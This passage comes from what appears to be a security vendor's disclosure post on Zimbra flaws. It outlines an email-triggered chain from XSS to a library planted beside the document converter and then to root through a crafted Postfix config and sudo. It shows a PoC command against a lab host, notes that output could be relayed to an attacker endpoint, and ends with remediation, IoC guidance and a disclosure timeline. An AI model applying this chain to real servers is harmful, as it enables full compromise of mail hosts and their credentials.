2.  **Browser to** **zimbra** **(**[**CVE-2026-93643**](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93643.md)**).** The script creates a private Briefcase document as the recipient and obtains its editor token. It uses that token in the [complete-save requests from Part 3](https://www.rapid7.com/blog/post/ve-zimbra-document-service-ssrf-and-rce-part-3/) to write a helper script and plant libpthread.so.0 beside the converter. A normal document conversion loads that library, which starts the helper as zimbra.
    
3.  **zimbra** **to** **root** **(**[**CVE-2026-50057**](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-50057.md)**).** The helper writes an isolated main.cf whose daemon_directory selects its replacement postfix-script, and creates the directories required by command_directory and queue_directory. Invoking postfix -c <config-dir> status through sudo executes that script as root while preserving the live MTA configuration.
    

The [combined PoC](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/pocs/chains/onlyoffice_same_message_xss_to_root_postfix.py) sends the email:

```
python3 pocs/chains/onlyoffice_same_message_xss_to_root_postfix.py \
  --smtp-host mail.lab.local \
  --victim victim@lab.local \
  --envelope-from attacker@lab.local --from-domain lab.local \
  --command id
```

The message must arrive in the Inbox: Zimbra skips calendar parsing for Junk, and moving it afterward does not restore the metadata required by this trigger. Selecting the Inbox message once is enough to run the complete chain.

The payload retrieves the root command's output through an OnlyOffice result file and, for the purpose of the demonstration, displays it via an alert in the recipient's browser:

*Figure 5: Root command output returned to the recipient's browser during the COUNTER-to-root demonstration.*

![part-4-figure-05-counter-root-alert.png](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/5694af5dbc9419b1.png)

After email delivery, the attacker can leave the exploit requests and result retrieval to the victim's browser. The injected script could forward the output to an attacker-controlled HTTPS endpoint, allowing the attacker to receive it without a direct web connection to Zimbra.

The library unlinks itself when loaded, before starting the helper. The helper removes its temporary files before publishing the result; the delivered email remains in the recipient's mailbox.

### Other combinations

The [other email-to-root examples](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/chains/email_to_root.md) use forged-share XSS in Classic and Modern, triggered when the recipient clicks **Accept Share**.

An attacker with one compromised ordinary account could also use [Part 1's impersonation flaw (CVE-2026-73571)](https://www.rapid7.com/blog/post/ve-breaking-zimbra-identity-boundaries-part-1/#email-impersonation-via-savedraftrequest-cve-2026-73571) to send such an invitation as the CEO or another user on the same mailbox server. The impersonated send uses Zimbra's API; the subsequent RCE and output relay can run through the recipient's browser.

The [public-document-to-root operators](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/chains/public_document_to_root.md) obtain an editor token from an existing public Briefcase document, reaching root without a victim browser when the selected local flaw affects the converter host.

The impersonation flaw was fixed in 10.1.17, and the COUNTER and forged-share XSS flaws in 10.1.21. The [DownloadAs ownership mitigation](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93643.md#patch-diffing) introduced in 10.1.21 can be undone by an administrator running extended permission repair; the writable converter was also exploitable after our upgrades to 10.1.22 and 10.1.23.

## Remediation

No complete fix is available for these four findings as of [ZCS 10.1.23](https://wiki.zimbra.com/wiki/Zimbra_Releases/10.1.23). Apply subsequent vendor fixes to each host running an affected component; the [tracker](https://github.com/jburgess-r7/zimbra-vulnerability-tracker) contains the patch analysis.

A [restricted sudo rule for the statistics monitor](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/detections/host.md#statistics-monitor) blocked the tested log-path attacks on 10.1.22 while preserving normal startup and shutdown. Removing the other affected sudo grants can disrupt service administration; the [interim-control guidance](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/detections/host.md#interim-controls-before-a-vendor-fix) explains those operational limits.

Fixing one of the flaws used in the demonstration breaks that combination. Other routes to root remain wherever an attacker can reach an unpatched RCE and an applicable local escalation.

## Indicators of compromise (IoCs)

Preserve sudo logs, including /var/log/auth.log and its rotations on Ubuntu, together with available process and file evidence. The tracker includes a [host investigation guide and log-hunting tool](https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/detections/host.md), with per-CVE indicators, usage examples and guidance on distinguishing legitimate administration from exploitation.

For the demonstrated email-to-root chain, correlate the delivered COUNTER message and Classic activity with the /zdocument requests discussed in [Part 3](https://www.rapid7.com/blog/post/ve-zimbra-document-service-ssrf-and-rce-part-3/), converter child processes and subsequent privileged Postfix execution. The PoCs can remove payload files and restore configuration, so investigators should also check historical logs for activity no longer evident on disk.

Confirmed root execution warrants investigating the host and the credentials and keys stored on it, beyond resetting the initially exposed mailbox password. Preserve the relevant evidence before rebuilding an affected server or replacing exposed secrets.

## Credit

The assessment was conducted by Jonah Burgess ([CryptoCat](https://linkedin.com/in/cryptocat)), Senior Security Researcher at Rapid7, in accordance with Rapid7's [vulnerability disclosure policy](https://www.rapid7.com/security/disclosure/).

## Disclosure timeline

-   **April 17, 2026:** Rapid7 submitted the Postfix, mailbox-launcher and Unbound findings as part of its initial report of 23 vulnerabilities.
    
-   **May 21, 2026:** Zimbra confirmed reproduction of the Postfix and mailbox-launcher findings and said remediation was in progress.
    
-   **August 19, 2026:** Rapid7 submitted the statistics-monitor finding as part of its second report of 32 vulnerabilities.
    
-   **August 31, 2026:** Rapid7 and Zimbra discussed remediation priorities.
    
-   **September 17–18, 2026:** Zimbra requested a 90-day hold on full technical details from the later report. Rapid7 agreed to November 23.
    
-   **September 24, 2026:** Rapid7 presented selected findings and the COUNTER-to-root chain at BruCON.
    
-   **October 13, 2026:** Rapid7 published [Part 1](https://www.rapid7.com/blog/post/ve-breaking-zimbra-identity-boundaries-part-1/) of this series.
    
-   **October 23, 2026:** Rapid7 published CVE records for CVE-2026-50056, CVE-2026-50057 and CVE-2026-93640.
    
-   **October 30, 2026:** Zimbra requested clarification of the CVSS scores for the Postfix, mailbox-launcher and Unbound findings.
    
-   **November 4, 2026:** Rapid7 supplied the scoring rationale, PoCs and fresh test results.
    
-   **November 27, 2026:** Rapid7 sent updated CVE details, requested triage and patch timelines, and gave advance notice of publication planned for December 2, 9 and 16.
    
-   **December 2, 2026:** Rapid7 published [Part 2](https://www.rapid7.com/blog/post/ve-calendar-forgery-and-stored-xss-in-zimbra-part-2/) and the expanded technical tracker. [ZCS 10.1.22](https://wiki.zimbra.com/wiki/Zimbra_Releases/10.1.22) also shipped that day, updating NGINX without fixing these four local findings.
    
-   **December 3, 2026:** Rapid7 published the CVE record for CVE-2026-93645.
    
-   **December 10, 2026:** Rapid7 published [Part 3](https://www.rapid7.com/blog/post/ve-zimbra-document-service-ssrf-and-rce-part-3/).
    
-   **December 17, 2026:** Zimbra released [ZCS 10.1.23](https://wiki.zimbra.com/wiki/Zimbra_Releases/10.1.23). Rapid7 published Part 4, the final entry of this series.
